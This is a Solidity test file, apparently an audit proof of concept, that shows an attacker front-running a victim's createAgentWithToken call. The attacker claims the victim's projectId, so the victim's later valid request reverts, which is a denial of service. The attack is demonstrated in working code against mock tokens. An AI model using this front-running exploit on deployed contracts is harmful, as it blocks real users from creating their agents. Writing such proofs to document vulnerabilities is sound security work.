// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_205_L09_r2 is ExhibitHarness {
    address constant ATTACKER = address(0xA11CE);
    address constant VICTIM1 = address(0xB0B1);
    address constant VICTIM2 = address(0xB0B2);

    function _setupPayments() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        address[3] memory users = [ATTACKER, VICTIM1, VICTIM2];
        for (uint256 i = 0; i < users.length; i++) {
            mockToken.mint(users[i], 1000e18);
            vm.prank(users[i]);
            mockToken.approve(address(blueprint), type(uint256).max);
        }
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("dos_blocked", 1);
        _setupPayments();

        bytes32 pid1 = bytes32(uint256(1));
        bytes32 pid2 = bytes32(uint256(2));
        string memory prop = "proposal";
        string memory url1 = "https://victim1.example";
        string memory url2 = "https://victim2.example";
        string memory urlA = "https://attacker.example";

        // Baseline: a fresh legitimate createAgentWithToken succeeds.
        bytes memory data1 = abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            pid1, prop, address(0), url1, address(mockToken)
        );
        vm.startPrank(VICTIM1);
        bool okBefore = _probe("createAgentWithToken", address(blueprint), data1);
        vm.stopPrank();
        assertTrue(okBefore, "baseline createAgent failed");

        // Attacker front-runs and claims the victim's projectId slot.
        vm.startPrank(ATTACKER);
        blueprint.createAgentWithToken(pid2, prop, address(0), urlA, address(mockToken));
        vm.stopPrank();

        // Victim's fresh, otherwise-valid request for the same projectId now reverts.
        bytes memory data2 = abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            pid2, prop, address(0), url2, address(mockToken)
        );
        vm.startPrank(VICTIM2);
        bool okAfter = _probe("createAgentWithToken", address(blueprint), data2);
        vm.stopPrank();
        assertFalse(okAfter, "victim2 createAgent succeeded despite front-run");
    }
}

